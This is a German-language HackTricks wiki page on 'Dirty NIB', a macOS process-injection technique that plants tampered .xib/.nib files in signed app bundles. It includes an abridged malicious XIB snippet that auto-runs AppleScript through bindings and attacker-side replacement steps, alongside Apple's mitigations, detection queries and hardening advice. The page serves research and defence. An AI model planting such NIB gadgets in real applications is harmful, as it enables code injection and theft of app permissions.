# <span class="translation-source-anchor" id="macos-dirty-nib"></span>Dirty NIB unter macOS

{{#include ../../../banners/hacktricks-training.md}}

Dirty NIB bezeichnet den Missbrauch von Interface-Builder-Dateien (.xib/.nib) innerhalb eines signierten macOS-App-Bundles, um vom Angreifer kontrollierte Logik im Zielprozess auszuführen und dadurch dessen Berechtigungen und TCC-Zugriffsrechte zu übernehmen. Diese Technik wurde ursprünglich von xpn (MDSec) dokumentiert und später von Sector7 verallgemeinert und erheblich erweitert, das auch Apples Schutzmaßnahmen in macOS 13 Ventura und macOS 14 Sonoma behandelt hat.<sup>[[1]](#references)[[2]](#references)</sup> Hintergrundinformationen und ausführliche Analysen finden Sie in den Referenzen am Ende.

> Kurz gesagt
> • Vor macOS 13 Ventura: Das Ersetzen der MainMenu.nib eines Bundles (oder einer anderen beim Start geladenen NIB-Datei) konnte zuverlässig eine Prozessinjektion und häufig eine Rechteausweitung bewirken.  
> • Seit macOS 13 (Ventura), mit Verbesserungen in macOS 14 (Sonoma): Die gründliche Überprüfung beim ersten Start, der Schutz von App-Bundles, Launch Constraints und die neue TCC-Berechtigung „App-Verwaltung“ verhindern weitgehend, dass andere Apps NIB-Dateien nach dem Start manipulieren. In bestimmten Nischenfällen sind Angriffe möglicherweise weiterhin durchführbar (z. B. wenn Tools desselben Entwicklers dessen eigene Apps verändern oder wenn der Benutzer Terminals die Berechtigung „App-Verwaltung“ oder „Vollzugriff auf Festplatte“ erteilt hat).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Was sind NIB-/XIB-Dateien?

NIB-Dateien (kurz für NeXT Interface Builder) sind serialisierte UI-Objektgraphen, die von AppKit-Apps verwendet werden. Moderne Xcode-Versionen speichern bearbeitbare XML-Dateien im Format .xib, die beim Erstellen in .nib-Dateien kompiliert werden. Eine typische App lädt ihre Hauptoberfläche über `NSApplicationMain()`, das den Schlüssel `NSMainNibFile` aus der Info.plist der App ausliest und den Objektgraphen zur Laufzeit instanziiert.

Wichtige Voraussetzungen für den Angriff:
- Beim Laden einer NIB werden beliebige Objective-C-Klassen instanziiert, ohne dass sie NSSecureCoding entsprechen müssen (Apples NIB-Loader verwendet ersatzweise `init`/`initWithFrame:`, wenn `initWithCoder:` nicht verfügbar ist).
- Cocoa Bindings können dazu missbraucht werden, beim Instanziieren von NIB-Dateien Methoden aufzurufen – auch über verkettete Aufrufe, für die keine Benutzerinteraktion erforderlich ist.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Ablauf einer Dirty-NIB-Injektion (aus Angreifersicht)

Der klassische Ablauf vor Ventura:
1) Eine schädliche .xib-Datei erstellen
- Ein `NSAppleScript`-Objekt hinzufügen (oder andere „Gadget“-Klassen wie `NSTask`).
- Ein `NSTextField` hinzufügen, dessen Titel die Nutzlast enthält (z. B. AppleScript oder Befehlsargumente).
- Ein oder mehrere `NSMenuItem`-Objekte hinzufügen und sie über Bindings so verknüpfen, dass sie Methoden für das Zielobjekt aufrufen.

2) Automatisch auslösen – ohne Klicks des Benutzers
- Mit Bindings das Ziel und den Selektor eines Menüelements festlegen und anschließend die private Methode `_corePerformAction` aufrufen, damit die Aktion beim Laden der NIB automatisch ausgeführt wird. So muss der Benutzer nicht auf eine Schaltfläche klicken.

Minimales Beispiel einer automatisch ausgelösten Aufrufkette innerhalb einer .xib-Datei (der Übersichtlichkeit halber gekürzt):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Damit wird beim Laden der NIB beliebiges AppleScript im Zielprozess ausgeführt.<sup>[[1]](#references)</sup> Erweiterte Aufrufketten können:
- Beliebige AppKit-Klassen instanziieren (z. B. `NSTask`) und Methoden ohne Argumente wie `-launch` aufrufen.
- Über den oben beschriebenen Binding-Trick beliebige Selektoren mit Objektargumenten aufrufen.
- AppleScriptObjC.framework laden, um eine Brücke zu Objective-C zu schlagen und sogar ausgewählte C-APIs aufzurufen.
- Auf älteren Systemen, die noch Python.framework enthalten, eine Brücke zu Python schlagen und dann mit `ctypes` beliebige C-Funktionen aufrufen (Forschung von Sector7).<sup>[[2]](#references)</sup>

3) Die Nib-Datei der App ersetzen
- target.app an einen beschreibbaren Speicherort kopieren, beispielsweise `Contents/Resources/MainMenu.nib` durch die schädliche Nib-Datei ersetzen und target.app ausführen. Vor Ventura führte Gatekeeper nach einer einmaligen Überprüfung bei nachfolgenden Starts nur oberflächliche Signaturprüfungen durch. Daher wurden nicht ausführbare Ressourcen (wie .nib-Dateien) nicht erneut überprüft.

Beispiel für eine AppleScript-Nutzlast für einen sichtbaren Test:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Moderne macOS-Schutzmaßnahmen (Ventura/Monterey/Sonoma/Sequoia)

Apple führte mehrere systemweite Schutzmaßnahmen ein, die die Möglichkeiten für Dirty NIB unter modernen macOS-Versionen erheblich einschränken:<sup>[[2]](#references)</sup>
- Gründliche Überprüfung beim ersten Start und Schutz von App-Bundles (macOS 13 Ventura)
  - Beim ersten Start einer beliebigen App (mit oder ohne Quarantänekennzeichnung) werden alle Ressourcen des Bundles einer gründlichen Signaturprüfung unterzogen. Danach ist das Bundle geschützt: Nur Apps desselben Entwicklers (oder Apps, denen die App dies ausdrücklich erlaubt) dürfen dessen Inhalt ändern. Andere Apps benötigen die neue TCC-Berechtigung „App-Verwaltung“, um in das Bundle einer anderen App schreiben zu können.
- Startbeschränkungen (macOS 13 Ventura)
  - System-Apps und mit macOS gebündelte Apple-Apps können nicht an einen anderen Ort kopiert und gestartet werden. Damit scheidet der Ansatz „nach /tmp kopieren, patchen und ausführen“ für Betriebssystem-Apps aus.
- Verbesserungen in macOS 14 Sonoma
  - Apple verschärfte die App-Verwaltung und behob bekannte Umgehungsmöglichkeiten (z. B. CVE‑2023‑40450), auf die Sector7 hingewiesen hatte. Python.framework wurde bereits zuvor entfernt (macOS 12.3), wodurch einige Rechteausweitungsketten unterbrochen wurden.
- Änderungen an Gatekeeper und Quarantäne
  - Eine ausführlichere Erörterung der Änderungen an Gatekeeper, Herkunftsnachweisen und Überprüfungen, die sich auf diese Technik ausgewirkt haben, finden Sie auf der unten angegebenen Seite.

> Praktische Auswirkungen
> • Unter Ventura und neueren Versionen können Sie die .nib-Datei einer Drittanbieter-App im Allgemeinen nicht ändern, es sei denn, Ihr Prozess verfügt über die Berechtigung „App-Verwaltung“ oder ist mit derselben Team-ID wie das Ziel signiert (z. B. Entwicklertools).  
> • Wenn Sie Shells oder Terminals die Berechtigung „App-Verwaltung“ oder „Vollzugriff auf Festplatte“ gewähren, wird diese Angriffsfläche effektiv für alles wieder geöffnet, was im Kontext dieses Terminals Code ausführen kann.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Startbeschränkungen umgehen

Startbeschränkungen verhindern ab Ventura, dass viele Apple-Apps von nicht standardmäßigen Speicherorten aus gestartet werden. Wenn Sie auf Arbeitsabläufe aus der Zeit vor Ventura angewiesen waren – etwa eine Apple-App in ein temporäres Verzeichnis zu kopieren, `MainMenu.nib` zu ändern und die App zu starten –, müssen Sie damit rechnen, dass dies ab Version 13.0 nicht mehr funktioniert.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Ziele und Nib-Dateien ermitteln (nützlich für Forschung und ältere Systeme)

- Apps finden, deren Benutzeroberfläche auf NIB-Dateien basiert:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Mögliche NIB-Ressourcen in einem Bundle finden:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Codesignaturen gründlich überprüfen (schlägt fehl, wenn Sie Ressourcen manipuliert und nicht erneut signiert haben):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Hinweis: Unter modernen macOS-Versionen verhindern Bundle-Schutz und TCC außerdem, dass Sie ohne entsprechende Berechtigung in das Bundle einer anderen App schreiben.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Tipps zur Erkennung und DFIR

- Integritätsüberwachung von Bundle-Ressourcen
  - Achten Sie auf Änderungen an mtime/ctime von `Contents/Resources/*.nib` und anderen nicht ausführbaren Ressourcen in installierten Apps.
- Unified Logs und Prozessverhalten
  - Überwachen Sie auf unerwartete AppleScript-Ausführung innerhalb von GUI-Apps sowie auf Prozesse, die AppleScriptObjC oder Python.framework laden. Beispiel:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Proaktive Prüfungen
  - Führen Sie regelmäßig für wichtige Apps `codesign --verify --deep` aus, um sicherzustellen, dass Ressourcen intakt bleiben.
- Berechtigungskontext
  - Prüfen Sie, wer oder was über TCC-Berechtigungen für „App-Verwaltung“ oder „Vollzugriff auf Festplatte“ verfügt (insbesondere Terminals und Verwaltungsagenten). Wenn Sie diese Berechtigungen allgemeinen Shells entziehen, verhindern Sie, dass Manipulationen im Stil von Dirty NIB trivial wieder aktiviert werden.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Absicherung (Entwickler und Verteidiger)

- Bevorzugen Sie programmatisch erstellte Benutzeroberflächen oder beschränken Sie, was aus NIB-Dateien instanziiert wird. Nehmen Sie keine leistungsfähigen Klassen (z. B. `NSTask`) in NIB-Objektgraphen auf und vermeiden Sie Bindungen, die indirekt Selektoren für beliebige Objekte aufrufen.
- Verwenden Sie die gehärtete Laufzeitumgebung mit Library Validation (bei modernen Apps bereits Standard). Das verhindert zwar nicht eigenständig die NIB-Injektion, blockiert aber das einfache Laden nativen Codes und zwingt Angreifer zu Payloads, die ausschließlich auf Skripten basieren.
- Fordern Sie in allgemeinen Tools keine weitreichenden Berechtigungen für die App-Verwaltung an und machen Sie sich nicht von ihnen abhängig. Wenn MDM die App-Verwaltung erfordert, trennen Sie diesen Kontext von benutzergesteuerten Shells.
- Überprüfen Sie regelmäßig die Integrität Ihres App-Bundles und sorgen Sie dafür, dass Ihre Aktualisierungsmechanismen Bundle-Ressourcen selbstständig reparieren.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Weiterführende Lektüre in HackTricks

Erfahren Sie mehr über Gatekeeper, Quarantäne und Herkunftsänderungen, die sich auf diese Technik auswirken:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [xpn – DirtyNIB (ursprünglicher Bericht mit einem Pages-Beispiel)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Prozessinjektion sichtbar machen: Alle macOS-Apps mit NIB-Dateien ausnutzen (5. April 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
